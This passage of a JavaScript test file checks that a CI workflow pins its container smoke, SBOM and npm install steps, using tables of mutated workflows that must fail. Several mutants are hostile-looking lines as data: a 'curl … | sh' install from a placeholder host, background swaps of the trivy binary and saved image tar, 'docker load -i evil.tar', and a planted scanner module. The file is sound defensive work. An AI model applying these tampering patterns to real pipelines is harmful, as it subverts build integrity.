    ['listing moved before the Trivy run', trivy(L(G8_LISTING), '').replace(L(G8_TRIVY), `${L(G8_LISTING)}${L(G8_TRIVY)}`), /Sidecar image SBOM: lines differ/],
    // the saved image is the one the smoke built: nothing else may build, retag, pull or select it (O1, O2, O10, O19, O20)
    ['a prep step before the smoke writes trivy.yaml (O2)', mutate(text, BUILD, `      - name: prep\n        run: |\n          printf 'scan:\\n  sbom-sources: [rekor]\\n' > trivy.yaml\n${BUILD}`), /names a Trivy config, module or cache path/],
    ['the advisory step writes trivy.yaml (O20)', mutate(text, '          echo "pinned : $PINNED"\n', '          printf \'pkg:\\n  types: [library]\\n\' > trivy.yaml\n          echo "pinned : $PINNED"\n'), /names a Trivy config, module or cache path/],
    ['a step before the smoke plants a module under $HOME/.trivy', mutate(text, BUILD, `      - name: prep\n        run: mkdir -p "$HOME/.trivy/modules" && cp m.wasm "$HOME/.trivy/modules/"\n${BUILD}`), /names a Trivy config, module or cache path/],
    // the whole job is pinned: any earlier step that could rewrite a Trivy input (config, module dir, cache, saved tar, tool) is a diff
    ['V2 module dir populated by a split spelling in the venv step', inVenv('mkdir -p "$RUNNER_TEMP/trivy-cache/mod""ules"'), /Python venv \(builds the synthetic ONNX fixture\): lines differ/],
    ['V2b module dir populated through a variable', inVenv('m=modules; mkdir -p "$RUNNER_TEMP/trivy-cache/$m"'), /Python venv \(builds the synthetic ONNX fixture\): lines differ/],
    ['V3 background writer of trivy.yaml in the advisory step', inAdv('( sleep 240; printf \'x\' > "tri""vy.yaml" ) &'), /Base-image digest freshness \(advisory: lines differ/],
    ['V3b background swap of the saved tar in the venv step', inVenv('( sleep 240; cp x "$RUNNER_TEMP/sidecar.tar" ) &'), /Python venv \(builds the synthetic ONNX fixture\): lines differ/],
    ['V3c background replacement of the trivy binary in the advisory step', inAdv('( sleep 240; cp x "$RUNNER_TEMP/bin/trivy" ) &'), /Base-image digest freshness \(advisory: lines differ/],
    ['coproc in the venv step', inVenv('coproc sleep 240'), /Python venv \(builds the synthetic ONNX fixture\): lines differ/],
    ['a step added before the smoke build', mutate(text, BUILD, `      - run: echo between\n${BUILD}`), /gate 8 pre-steps: expected 5 steps, found 6/],
    ['setup-python 3.13 in gate 8', mutate(text, "          python-version: '3.12'\n      - name: Python venv (builds", "          python-version: '3.13'\n      - name: Python venv (builds"), /gate 8 pre-steps: step 1 must be exactly/],
    ['gate 8 job timeout 90', mutate(text, '    timeout-minutes: 45\n', '    timeout-minutes: 90\n'), /gate 8 job header must be exactly/],
    ['gate 8 job with an env', mutate(text, '    name: gate 8 - sidecar container smoke\n', '    name: gate 8 - sidecar container smoke\n    env:\n      TRIVY_SKIP_DIRS: docker\n'), /gate 8 job header must be exactly/],
    ['advisory step made blocking', mutate(text, '        continue-on-error: true\n        run: |\n          PINNED=', '        run: |\n          PINNED='), /Base-image digest freshness \(advisory: continue-on-error must be true/],
    ['smoke step gets INGUARD_SIDECAR_IMAGE env', mutate(text, BUILD, BUILD.replace('        run:', '        env:\n          INGUARD_SIDECAR_IMAGE: inguard-sidecar:tested\n        run:')), /build-and-smoke step must have only name and run|INGUARD_SIDECAR_IMAGE must not appear/],
    ['smoke step gets another line', mutate(text, BUILD, BUILD.replace('        run: bash docker/test-sidecar-container.sh', '        run: |\n          bash docker/test-sidecar-container.sh\n          docker tag busybox inguard-sidecar:smoke')), /build-and-smoke step must be exactly the one line/],
    ['smoke step gets a preceding line', mutate(text, BUILD, BUILD.replace('        run: bash docker/test-sidecar-container.sh', '        run: |\n          docker tag busybox inguard-sidecar:smoke\n          bash docker/test-sidecar-container.sh')), /build-and-smoke step must be exactly the one line/],
    ['smoke step with working-directory', mutate(text, BUILD, BUILD.replace('        run:', '        working-directory: docker\n        run:')), /build-and-smoke step must have only name and run/],
    ['docker tag in the venv step before the smoke', mutate(text, '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n      - name: Base-image digest', '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n          docker tag python:3.12-slim inguard-sidecar:smoke\n      - name: Base-image digest'), /a docker tag line outside the smoke script/],
    ['docker pull and tag in the advisory step', mutate(text, "          echo \"pinned : $PINNED\"\n", "          docker pull python:3.12-slim && docker tag python:3.12-slim inguard-sidecar:smoke\n          echo \"pinned : $PINNED\"\n"), /a docker (?:pull|tag) line outside the smoke script/],
    ['docker load in a step before the smoke', mutate(text, '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n      - name: Base-image digest', '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n          docker load -i evil.tar\n      - name: Base-image digest'), /a docker load line outside the smoke script/],
    ['smoke step selects another tag by env AND a pre-tag (O19)', mutate(mutate(text, '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n      - name: Base-image digest', '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n          docker pull python:3.12-slim && docker tag python:3.12-slim inguard-sidecar:smoke\n      - name: Base-image digest'), BUILD, BUILD.replace('        run:', '        env:\n          INGUARD_SIDECAR_IMAGE: inguard-sidecar:tested\n        run:')), /build-and-smoke step must have only name and run/],
    // ---- gate 8: tag, installers, order, assertions, upload
    ['docker save of another tag', inG8('docker save inguard-sidecar:smoke', 'docker save inguard-sidecar:ci'), /docker save tag \[inguard-sidecar:ci\]|Sidecar image SBOM: lines differ/],
    ['smoke script builds another default tag', text, /docker save tag \[inguard-sidecar:smoke\] must be the smoke script's tag inguard-sidecar:other|differs from the smoke script's/, SIDECAR_SH.replace('inguard-sidecar:smoke}"', 'inguard-sidecar:other}"')],
    ['smoke script without a default tag', text, /IMAGE default tag not found/, SIDECAR_SH.replace('IMAGE="${INGUARD_SIDECAR_IMAGE:-inguard-sidecar:smoke}"', 'IMAGE="x"')],
    ['docker save dropped', inG8(L('docker save inguard-sidecar:smoke -o "$RUNNER_TEMP/sidecar.tar"'), ''), /Sidecar image SBOM: lines differ|docker save tag \[\]/],
    ['cosign installer dropped', inG8(L('bash scripts/install-cosign.sh "$RUNNER_TEMP/bin"'), ''), /Verified cosign and trivy installers: lines differ/],
    ['trivy installer dropped', inG8(L('bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"'), ''), /Verified cosign and trivy installers: lines differ/],
    ['trivy installer replaced by curl | sh', inG8(L('bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"'), L('curl -fsSL https://example.invalid/install.sh | sh')), /lines differ|forbidden form/],
    ['image SBOM steps before the smoke build', mutate(mutate(text, G8_BLOCK, ''), BUILD, `${G8_BLOCK}${BUILD}`), /must be exactly the 4 steps after the build-and-smoke step|step 0 must be|lines differ/],
    ['image SBOM jq without the onnxruntime check', inG8(' and ([.components[].name] | index("onnxruntime") != null)', ''), /Assert the image SBOM: lines differ/],
    ['image SBOM jq checks another name', inG8('index("onnxruntime")', 'index("numpy")'), /Assert the image SBOM: lines differ/],
    ['image SBOM jq reads the metadata name', inG8('[.components[].name]', '[.metadata.component.name]'), /Assert the image SBOM: lines differ/],
    ['image SBOM jq without the components check', inG8(' and (.components | length) > 0', ''), /Assert the image SBOM: lines differ/],
    ['image SBOM jq without the bomFormat check', inG8('.bomFormat == "CycloneDX" and ', ''), /Assert the image SBOM: lines differ/],
    ['image SBOM jq swallowed', inG8(G8_JQ, `${G8_JQ} || true`), /lines differ|forbidden form/],
    ['image SBOM jq reads another file', inG8(`!= null)' ${SBOM_IMG_FILE}`, `!= null)' ${SBOM_NPM_FILE}`), /Assert the image SBOM: lines differ/],
    ['image SBOM jq step removed', inG8(ASSERT8, ''), /expected 4 steps, found 3|must be exactly the 4 steps/],
    ['image SBOM upload removed', inG8(UP8, ''), /expected 4 steps, found 3|must be exactly the 4 steps/],
    ['image SBOM upload of another path', inG8(`path: ${SBOM_IMG_FILE}`, `path: ${SBOM_NPM_FILE}`), /step 3 must be exactly/],
    ['image SBOM upload silent on a missing file', inG8('if-no-files-found: error', 'if-no-files-found: ignore'), /step 3 must be exactly/],
    ['image SBOM upload only on failure', inG8(UP8, UP8.replace('        with:', '        if: failure()\n        with:')), /step 3 must be exactly/],
    ['trivy step conditional', inG8(TRIVY_HEAD, TRIVY_HEAD.replace('        run:', '        if: always()\n        run:')), /step key if is not allowed/],
    ['trivy step with an env (TRIVY_SCANNERS style)', inG8(TRIVY_HEAD, TRIVY_HEAD.replace('        run:', '        env:\n          TRIVY_SCANNERS: vuln\n        run:')), /step key env is not allowed/],
    ['a step appended after the upload', text.replace(UP8, `${UP8}      - run: echo done\n`), /must be exactly the 4 steps after the build-and-smoke step/],
    ['a step between the build and the SBOM', text.replace(G8_BLOCK, `      - run: echo between\n${G8_BLOCK}`), /must be exactly the 4 steps after the build-and-smoke step|step 0 must be/],
  ];
  const EXPECTED_MUTANTS = 114;
  assert.equal(mutants.length, EXPECTED_MUTANTS, 'the mutant table length is pinned; update it with the table');
  for (const [name, mutated, re, sh] of mutants) {
    const problems = sbomProblems(mutated, sh ?? SIDECAR_SH);
    assert.ok(problems.length > 0, `mutant must fail sbomProblems: ${name}`);
    assert.match(problems.join('\n'), re, `mutant ${name} must fail for its intended reason; got: ${problems.join(' || ').slice(0, 400)}`);
    // an edit of ci.yml also moves the committed surface (an unregenerated fixture fails); the script-only mutants leave ci.yml alone
    if (sh === undefined) assert.ok(surfaceProblems(mutated).length > 0, `mutant must move the committed surface: ${name}`);
  }
});

// ---- Task 002-30 (AC-2.6, AC-2.7, Q-10): gate 10, the arm64 container smoke ------------------------------------------
// Job `container-arm64` is gate 8 without the advisory step and the SBOM steps, on the native arm64 runner. Like gate 8 it is pinned step by step
// (kinds, `uses` shapes, keys, logical lines): the smoke script is the shared docker/test-sidecar-container.sh and nothing else may run in the job.
const G10_SMOKE_NAME = 'Build and run the hardened sidecar container smoke (native arm64)';
const G10_SPEC = [
  G8_PRE[0],
  G8_PRE[1],
  G8_PRE[2],
  { label: G10_SMOKE_NAME, lines: ['bash docker/test-sidecar-container.sh'] },
];
/** Job `container-arm64`: header (name, runs-on, timeout, exact key set), the pinned steps, and the rules that keep the tested image the one the smoke builds. */
function gate10Problems(yamlText) {
  const out = [];
  const j = YAML.parse(yamlText).jobs?.['container-arm64'];
  if (!j) return ['job container-arm64 is missing'];
  if (j.name !== 'gate 10 - sidecar container smoke (arm64)' || j['runs-on'] !== 'ubuntu-24.04-arm' || j['timeout-minutes'] !== 45 || Object.keys(j).sort().join(',') !== 'name,runs-on,steps,timeout-minutes') out.push(`gate 10 job header must be exactly name, runs-on ubuntu-24.04-arm, timeout-minutes 45, steps; got ${JSON.stringify({ ...j, steps: undefined })}`);
  const steps = stepsOf(j);
  out.push(...pinnedStepsProblems(steps, G10_SPEC, 'gate 10'));
  if (/INGUARD_SIDECAR_IMAGE/.test(yamlText)) out.push('INGUARD_SIDECAR_IMAGE must not appear in ci.yml (the smoke builds its default tag)');
  for (const s of steps) for (const l of scriptLogical(s.run ?? '')) if (/\bdocker\s+(?:image\s+)?(?:tag|pull|load|import|commit|build|rmi|save)\b/.test(l)) out.push(`gate 10: a docker line outside the smoke script could replace the tested image: ${l}`);
  return out;
}

/** Every pin of an aarch64 lock has a hashed pure-Python or cp312 / abi3 manylinux aarch64 wheel (`--hash` line matched by its `# <sha256> <file>` manifest line). */
function aarch64LockProblems(rel, lock) {
  const out = [];
  for (const block of lock.split(/\n(?=[A-Za-z0-9][A-Za-z0-9._-]*==)/).filter((b) => /^[A-Za-z0-9][A-Za-z0-9._-]*==/.test(b))) {
    const hashes = new Set([...block.matchAll(/--hash=sha256:([0-9a-f]{64})/g)].map((m) => m[1]));
    const ok = [...block.matchAll(/^# ([0-9a-f]{64}) (\S+\.whl)$/gm)].some(([, h, f]) => hashes.has(h) && (/-none-any\.whl$/.test(f) || /-(?:cp312-cp312|cp3\d+-abi3)-(?:\S+\.)?manylinux[^-]*aarch64\.whl$/.test(f)));
    if (!ok) out.push(`${rel}: ${block.slice(0, block.indexOf('=='))} has no hashed pure or cp312 / abi3 manylinux aarch64 wheel`);
  }
  return out;
}
/** AC-2.6 native: the shared script and the Dockerfile build and run for the host platform (gate 8 x86_64, gate 10 arm64). */
const codeOnly = (t) => t.split('\n').filter((x) => !/^\s*#/.test(x)).join('\n');
const PLATFORM_RE = /--platform\b|DOCKER_DEFAULT_PLATFORM/;
const platformProblems = (sh, df) => [['docker/test-sidecar-container.sh', sh], ['docker/sidecar.Dockerfile', df]].filter(([, x]) => PLATFORM_RE.test(codeOnly(x))).map(([rel]) => `${rel}: platform override`);

test('Task 002-30 TC-UNIT-01 (AC-2.6): gate 10 is pinned, installs every lock with --require-hashes and runs the shared smoke script', () => {
  assert.deepEqual(gate10Problems(text), []);
  assert.deepEqual(gateProblems(text), []);
  assert.deepEqual(surfaceProblems(text), []);
  assert.deepEqual(checkovSchemaProblems(wf), []);
  const j = jobs['container-arm64'];
  assert.equal(j['runs-on'], 'ubuntu-24.04-arm');
  assert.equal(j['continue-on-error'], undefined);
  const l = linesOf(j);
  for (const lock of ['scripts/requirements-pip.lock', 'ci/locks/dev-cp312.lock', 'docker/requirements-build.lock']) {
    assertLine(l, literal(`.venv/bin/python -m pip install --require-hashes --only-binary=:all: -r ${lock}`));
  }
  assertLine(l, literal('.venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .'));
  assertLine(l, literal('bash docker/test-sidecar-container.sh'));
  assert.ok(stepsOf(j).every((s) => s['continue-on-error'] === undefined && s.env === undefined && s.if === undefined), 'no continue-on-error, env or if in gate 10');
  // the only job on the arm64 label; gate 8 keeps the x86_64 one
  assert.deepEqual(Object.entries(jobs).filter(([, v]) => v['runs-on'] === 'ubuntu-24.04-arm').map(([k]) => k), ['container-arm64']);
  assert.equal(jobs.container['runs-on'], 'ubuntu-24.04');
  // every pin of both aarch64 locks has a hashed pure or cp312 / abi3 manylinux aarch64 wheel (python/tests/test_locks.py checks the manifests offline)
  for (const rel of ['docker/requirements-sidecar.lock', 'ci/locks/dev-cp312.lock']) assert.deepEqual(aarch64LockProblems(rel, fs.readFileSync(path.join(REPO, rel), 'utf8')), []);
  // AC-2.6 native build: no platform override in the shared script or the Dockerfile (the QEMU fallback must relax this on purpose)
  assert.deepEqual(platformProblems(SIDECAR_SH_TEXT, SIDECAR_DF_TEXT), []);
  const dockerfile = fs.readFileSync(path.join(REPO, 'docker', 'sidecar.Dockerfile'), 'utf8');
  assert.match(dockerfile, /^ARG PYTHON_IMAGE=python:3\.12-slim@sha256:[0-9a-f]{64}$/m);
});

test('Task 002-30 mutants (in memory, ci.yml): each fails gate10Problems for its intended reason and moves the committed surface', () => {
  const G10_AT = text.indexOf('\n  container-arm64:\n');
  const G10_END = text.indexOf('\n  # ---- Gate 9');
  assert.ok(G10_AT > 0 && G10_END > G10_AT);
  const in10 = (from, to) => text.slice(0, G10_AT) + mutate(text.slice(G10_AT, G10_END), from, to) + text.slice(G10_END);
  const SMOKE10 = `      - name: ${G10_SMOKE_NAME}\n        run: bash docker/test-sidecar-container.sh\n`;
  const LOCK10 = '          .venv/bin/python -m pip install --require-hashes --only-binary=:all: -r ci/locks/dev-cp312.lock\n';
  const VENV10_LAST = '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n';
  const mutants = [
    ['dev lock installed without --require-hashes', in10(LOCK10, LOCK10.replace('--require-hashes ', '')), /Python venv \(builds the synthetic ONNX fixture\): lines differ/],
    ['dev lock installed without --only-binary', in10(LOCK10, LOCK10.replace(' --only-binary=:all:', '')), /lines differ/],
    ['pip lock installed without --require-hashes', in10('--require-hashes --only-binary=:all: -r scripts/requirements-pip.lock', '--only-binary=:all: -r scripts/requirements-pip.lock'), /lines differ/],
    ['build lock installed without --require-hashes', in10('--require-hashes --only-binary=:all: -r docker/requirements-build.lock', '--only-binary=:all: -r docker/requirements-build.lock'), /lines differ/],
    ['build lock install dropped', in10('          .venv/bin/python -m pip install --require-hashes --only-binary=:all: -r docker/requirements-build.lock\n', ''), /lines differ/],
    ['dev lock install by a plain requirements file', in10(LOCK10, '          .venv/bin/python -m pip install -r ci/locks/dev-cp312.lock\n'), /lines differ/],
    ['project installed with build isolation and deps', in10('--no-deps --no-index --no-build-isolation -e .', '-e .'), /lines differ/],
    ['runner label x86_64', in10('runs-on: ubuntu-24.04-arm', 'runs-on: ubuntu-24.04'), /gate 10 job header must be exactly/],
    ['runner label ubuntu-latest', in10('runs-on: ubuntu-24.04-arm', 'runs-on: ubuntu-latest'), /gate 10 job header must be exactly/],
    ['runner label of another arm image', in10('runs-on: ubuntu-24.04-arm', 'runs-on: ubuntu-22.04-arm'), /gate 10 job header must be exactly/],
    ['job timeout 90', in10('timeout-minutes: 45', 'timeout-minutes: 90'), /gate 10 job header must be exactly/],
    ['job renamed', in10('name: gate 10 - sidecar container smoke (arm64)', 'name: gate 10 - sidecar container smoke'), /gate 10 job header must be exactly/],
    ['job with an env', in10('    name: gate 10 - sidecar container smoke (arm64)\n', '    name: gate 10 - sidecar container smoke (arm64)\n    env:\n      DOCKER_BUILDKIT: "0"\n'), /gate 10 job header must be exactly/],
    ['job conditional', in10('    name: gate 10 - sidecar container smoke (arm64)\n', '    name: gate 10 - sidecar container smoke (arm64)\n    if: false\n'), /gate 10 job header must be exactly/],
    ['job continue-on-error', in10('    name: gate 10 - sidecar container smoke (arm64)\n', '    name: gate 10 - sidecar container smoke (arm64)\n    continue-on-error: true\n'), /gate 10 job header must be exactly/],
    ['smoke step continue-on-error', in10(SMOKE10, SMOKE10.replace('        run:', '        continue-on-error: true\n        run:')), /continue-on-error is not allowed/],
    ['smoke step with an env', in10(SMOKE10, SMOKE10.replace('        run:', '        env:\n          INGUARD_PORT: "9090"\n        run:')), /step key env is not allowed/],
    ['smoke step selects another tag', in10(SMOKE10, SMOKE10.replace('        run:', '        env:\n          INGUARD_SIDECAR_IMAGE: inguard-sidecar:tested\n        run:')), /step key env is not allowed|INGUARD_SIDECAR_IMAGE must not appear/],
    ['smoke script other than the shared one', in10('run: bash docker/test-sidecar-container.sh', 'run: bash docker/test-sidecar-arm64.sh'), /lines differ/],
    ['smoke script run with sh', in10('run: bash docker/test-sidecar-container.sh', 'run: sh docker/test-sidecar-container.sh'), /lines differ/],
    ['smoke script swallowed', in10('run: bash docker/test-sidecar-container.sh', 'run: bash docker/test-sidecar-container.sh || true'), /lines differ|forbidden form/],
    ['smoke step gets a docker tag line', in10(SMOKE10, SMOKE10.replace('        run: bash docker/test-sidecar-container.sh', '        run: |\n          docker tag busybox inguard-sidecar:smoke\n          bash docker/test-sidecar-container.sh')), /lines differ|a docker line outside the smoke script/],
    ['smoke step with an eval', in10(SMOKE10, SMOKE10.replace('        run: bash docker/test-sidecar-container.sh', '        run: eval "bash docker/test-sidecar-container.sh"')), /lines differ|forbidden form/],
    ['smoke step runs under QEMU platform flag', in10('run: bash docker/test-sidecar-container.sh', 'run: DOCKER_DEFAULT_PLATFORM=linux/arm64 bash docker/test-sidecar-container.sh'), /lines differ/],
    ['a step added after the smoke', in10(SMOKE10, `${SMOKE10}      - run: echo done\n`), /gate 10: expected 4 steps, found 5/],
    ['a step added before the smoke', in10(SMOKE10, `      - run: echo between\n${SMOKE10}`), /gate 10: expected 4 steps, found 5/],
    ['an SBOM upload added', in10(SMOKE10, `${SMOKE10}      - uses: ${SBOM_UPLOAD_USES} # v7.0.2\n        with:\n          name: x\n          path: x\n`), /gate 10: expected 4 steps, found 5/],
    ['a docker save step added', in10(SMOKE10, `${SMOKE10}      - run: docker save inguard-sidecar:smoke -o x.tar\n`), /expected 4 steps|a docker line outside the smoke script/],
    ['a step added inside the venv step', in10(VENV10_LAST, `${VENV10_LAST}          docker load -i evil.tar\n`), /lines differ|a docker line outside the smoke script/],
    ['smoke step removed', in10(SMOKE10, ''), /expected 4 steps, found 3|missing step/],
    ['checkout with persisted credentials', in10('persist-credentials: false', 'persist-credentials: true'), /gate 10: step 0 must be exactly/],
    ['checkout by a floating tag', in10('actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1', 'actions/checkout@v7'), /gate 10: step 0 must be exactly/],
    ['setup-python 3.13', in10("python-version: '3.12'", "python-version: '3.13'"), /gate 10: step 1 must be exactly/],
    ['setup-python by a floating tag', in10('actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0 # v7.1.0', 'actions/setup-python@v7'), /gate 10: step 1 must be exactly/],
    ['setup-qemu added as a step (the fallback is not this job)', in10(SMOKE10, `      - uses: docker/setup-qemu-action@c7c53464625b32c7a7e944ae62b3e17d2b600130\n${SMOKE10}`), /expected 4 steps, found 5/],
    ['job removed (renamed key)', mutate(text, '\n  container-arm64:\n', '\n  container-arm64-renamed:\n'), /job container-arm64 is missing/],
  ];
  const EXPECTED_MUTANTS = 36;
  assert.equal(mutants.length, EXPECTED_MUTANTS, 'the mutant table length is pinned; update it with the table');
  for (const [name, mutated, re] of mutants) {
    const problems = gate10Problems(mutated);
    assert.ok(problems.length > 0, `mutant must fail gate10Problems: ${name}`);
    assert.match(problems.join('\n'), re, `mutant ${name} must fail for its intended reason; got: ${problems.join(' || ').slice(0, 400)}`);
    assert.ok(surfaceProblems(mutated).length > 0, `mutant must move the committed surface: ${name}`);
  }
  // plants in the shared script and the Dockerfile (not ci.yml, so no surface check): each trips the native-build check
  const sh = SIDECAR_SH_TEXT;
  const df = SIDECAR_DF_TEXT;
  const plants = [
    ['docker build --platform', mutate(sh, 'docker build -f', 'docker build --platform linux/amd64 -f'), df],
    ['docker run --platform', mutate(sh, 'docker run -d --name', 'docker run -d --platform=linux/amd64 --name'), df],
    ['FROM --platform in the Dockerfile', sh, mutate(df, 'FROM ${PYTHON_IMAGE}\nLABEL', 'FROM --platform=linux/amd64 ${PYTHON_IMAGE}\nLABEL')],
    ['exported DOCKER_DEFAULT_PLATFORM', mutate(sh, 'set -euo pipefail\n', 'set -euo pipefail\nexport DOCKER_DEFAULT_PLATFORM=linux/amd64\n'), df],
  ];
  assert.equal(plants.length, 4);
  for (const [name, s, d] of plants) assert.ok(platformProblems(s, d).length > 0, `plant must trip the native-build check: ${name}`);
  // plants in a lock: each must give a non-empty aarch64LockProblems
  const lockRel = 'ci/locks/dev-cp312.lock';
  const lock = fs.readFileSync(path.join(REPO, lockRel), 'utf8');
  const lockPlants = [
    ['onnxruntime aarch64 --hash line deleted', lock.replace(/(onnxruntime==\S+ \\\n(?:    --hash=\S+ \\\n)*)    --hash=sha256:e36c[0-9a-f]+\n/, (m, a) => a.replace(/ \\\n$/, '\n'))],
    ['rpds-py aarch64 manifest line relabelled x86_64', lock.replace(/^(# [0-9a-f]{64} rpds_py-\S+)aarch64(\.manylinux2014_)aarch64\.whl$/m, '$1x86_64$2x86_64.whl').replace('manylinux_2_17_aarch64.', 'manylinux_2_17_x86_64.')],
  ];
  for (const [name, bad] of lockPlants) {
    assert.notEqual(bad, lock, `plant changed nothing: ${name}`);
    assert.ok(aarch64LockProblems(lockRel, bad).length > 0, `plant must fail aarch64LockProblems: ${name}`);
  }
  // the gate 8 pin and the gate 10 pin are independent: a gate 10 edit leaves gate 8 green
  assert.deepEqual(sbomProblems(in10('timeout-minutes: 45', 'timeout-minutes: 90')), []);
});

// ---- Q-17: every `npm ci` of ci.yml carries --no-audit and runs under a step timeout ---------------------------------
// CI run 46856009734: `npm ci --prefix eval --ignore-scripts` printed its summary and never exited; the 30-minute job timeout cancelled the
// job. The cause is unknown: --no-audit is hygiene (gate 6 audits both trees) and the step timeout is the mitigation.
// npm resolves aliases and unique prefixes (npm 11 lib/utils/cmd-list.js `deref`): ic, isntall-clean, install-cl -> ci; sit, install-ci -> install-ci-test.
// Instead of mirroring that table, every npm call of ci.yml names its subcommand canonically, from a closed list.
const NPM_SUBCOMMANDS = new Set(['ci', 'run', 'test', 'audit', 'sbom']);
const NPM_VALUE_OPTS = new Set(['--prefix', '-C', '--workspace', '-w', '--loglevel']);
const Q17_MAX_TIMEOUT = 15;
function npmSubcommand(w) {
  for (let k = 1; k < w.length; k += 1) {
    if (NPM_VALUE_OPTS.has(w[k])) { k += 1; continue; }
    if (!w[k].startsWith('-')) return w[k];
  }
  return null;
}
/** Every npm call (`npm`, a path ending in /npm, or npm-cli.js) in any run step, with its subcommand. */
function npmCalls(doc) {
  const out = [];
  for (const [jn, job] of Object.entries(doc.jobs)) stepsOf(job).forEach((st, i) => {
    if (typeof st.run !== 'string') return;
    for (const line of scriptLogical(st.run)) for (const seg of unquotedShell(stripComment(line)).split(/&&|\|\||[;|()\n]/)) {
      const w = seg.trim().split(/\s+/).map((x) => x.replace(/^"|"$/g, '')).filter((x) => x !== '');
      const at = w.findIndex((x) => ['npm', 'npm-cli.js'].includes(x.split('/').pop()));
      if (at >= 0) out.push({ job: jn, step: i, name: st.name ?? line.slice(0, 40), words: w.slice(at), sub: npmSubcommand(w.slice(at)), timeout: st['timeout-minutes'] });
    }
  });
  return out;
}
const npmCiInvocations = (doc) => npmCalls(doc).filter((c) => c.sub === 'ci');
/** Each npm ci invocation has --no-audit and sits in a step with a positive `timeout-minutes` of at most 15. */
function q17Problems(yamlText) {
  const out = [];
  for (const c of npmCalls(YAML.parse(yamlText))) if (!NPM_SUBCOMMANDS.has(c.sub)) out.push(`${c.job} step ${c.step}: npm subcommand ${JSON.stringify(c.sub)} must be one of ${[...NPM_SUBCOMMANDS].join(', ')}, spelled canonically: ${c.words.join(' ')}`);
  const found = npmCiInvocations(YAML.parse(yamlText));
  for (const inv of found) {
    const where = `${inv.job} step ${inv.step} "${inv.name}"`;
    if (!inv.words.includes('--no-audit')) out.push(`${where}: npm ci without --no-audit: ${inv.words.join(' ')}`);
    if (!(typeof inv.timeout === 'number' && inv.timeout > 0 && inv.timeout <= Q17_MAX_TIMEOUT)) out.push(`${where}: npm ci in a step without a positive timeout-minutes of at most ${Q17_MAX_TIMEOUT} (got ${JSON.stringify(inv.timeout)})`);
  }
  // the inventory itself is pinned: seven root installs and the two eval installs
  if (found.length !== 9) out.push(`expected 9 npm ci invocations (seven root installs, eval installs of gates 2 and 7), found ${found.length}`);
  return out;
}
test('Q-17: every npm ci of ci.yml carries --no-audit under a step timeout of 1..15 minutes; spelling variants and mutants fail', () => {
  assert.deepEqual(q17Problems(text), []);
  assert.deepEqual(gateProblems(text), []);
  assert.deepEqual(checkovSchemaProblems(wf), []);
  const found = npmCiInvocations(wf);
  assert.equal(found.filter((f) => f.words.includes('--prefix')).length, 2, 'the eval installs are gate 2 and gate 7');
  assert.deepEqual(found.map((f) => f.timeout).sort((a, b) => a - b), [10, 10, 10, 10, 10, 10, 15, 15, 15], 'timeouts: 10 for pure npm steps, 15 where pip installs share the step');
  const nth = (src, what, to, n) => { let at = -1; for (let k = 0; k <= n; k += 1) at = src.indexOf(what, at + 1); assert.ok(at >= 0, `${what} #${n}`); return src.slice(0, at) + to + src.slice(at + what.length); };
  const CI_ROOT = 'npm ci --ignore-scripts --no-audit';
  const rootCount = text.split(CI_ROOT).length - 1;
  assert.equal(rootCount, 7, 'seven root installs carry the pinned form');
  const mutants = [];
  for (let n = 0; n < rootCount; n += 1) mutants.push([`root install #${n}: --no-audit dropped`, nth(text, CI_ROOT, 'npm ci --ignore-scripts', n), /npm ci without --no-audit/]);
  for (let n = 0; n < 2; n += 1) mutants.push([`eval install #${n}: --no-audit dropped`, nth(text, 'npm ci --prefix eval --ignore-scripts --no-audit', 'npm ci --prefix eval --ignore-scripts', n), /npm ci without --no-audit/]);
  // step timeouts of each invocation's step: removed / 0 / 60 / a string (edited in the parsed document; comments do not matter to the checks)
  const editStepTimeout = (inv, value) => {
    const doc = YAML.parse(text);
    const st = doc.jobs[inv.job].steps[inv.step];
    if (value === undefined) delete st['timeout-minutes'];
    else st['timeout-minutes'] = value;
    return YAML.stringify(doc);
  };
  for (const [what, value, re] of [['removed', undefined, /without a positive timeout-minutes/], ['0', 0, /without a positive timeout-minutes/], ['60', 60, /at most 15 \(got 60\)/], ['a string', '10', /without a positive timeout-minutes/]]) {
    found.forEach((inv, n) => mutants.push([`step timeout of invocation #${n} (${inv.job}) ${what}`, editStepTimeout(inv, value), re]));
  }
  // spelling variants of an extra install
  const GATE11_STEP = '      - name: Install the locked dependencies without lifecycle scripts\n';
  const extra = (run) => mutate(text, GATE11_STEP, `      - run: ${run}\n${GATE11_STEP}`);
  for (const run of ['npm --prefix eval ci --ignore-scripts', 'npm ci --prefix eval --ignore-scripts', 'npm clean-install --ignore-scripts', 'npm --prefix=eval ci', 'cd eval && npm ci', 'npm run build; npm ci --ignore-scripts']) mutants.push([`a third install: ${run}`, extra(run), /npm ci without --no-audit|expected 9 npm ci invocations|npm subcommand/]);
  for (const run of ['npm ic --ignore-scripts', 'npm isntall-clean', 'npm sit', 'npm install-cl', 'npm install-ci', 'npm i --ignore-scripts']) mutants.push([`an alias or prefix: ${run}`, extra(run), /npm subcommand/]);
  mutants.push(['node npm-cli.js ci is a tenth ci call', extra('node /usr/lib/node_modules/npm/bin/npm-cli.js ci --ignore-scripts'), /npm ci without --no-audit|expected 9 npm ci invocations/]);
  for (const [name, mutated, re] of mutants) {
    const problems = q17Problems(mutated);
    assert.match(problems.join('\n'), re, `mutant ${name}: ${problems.join(' || ')}`);
    assert.ok(surfaceProblems(mutated).length > 0, `mutant must move the committed surface: ${name}`);
  }
  // a timeout of 0 or a non-number is also refused by the 002-26 switch-off rule (a string through badTimeout)
  assert.match(gateProblems(editStepTimeout(found[0], 0)).join('\n'), /timeout-minutes must be a positive number/);
  assert.match(gateProblems(editStepTimeout(found[0], '10')).join('\n'), /timeout-minutes must be a positive number/);
  assert.equal(mutants.length, rootCount + 2 + 4 * found.length + 6 + 7);
});

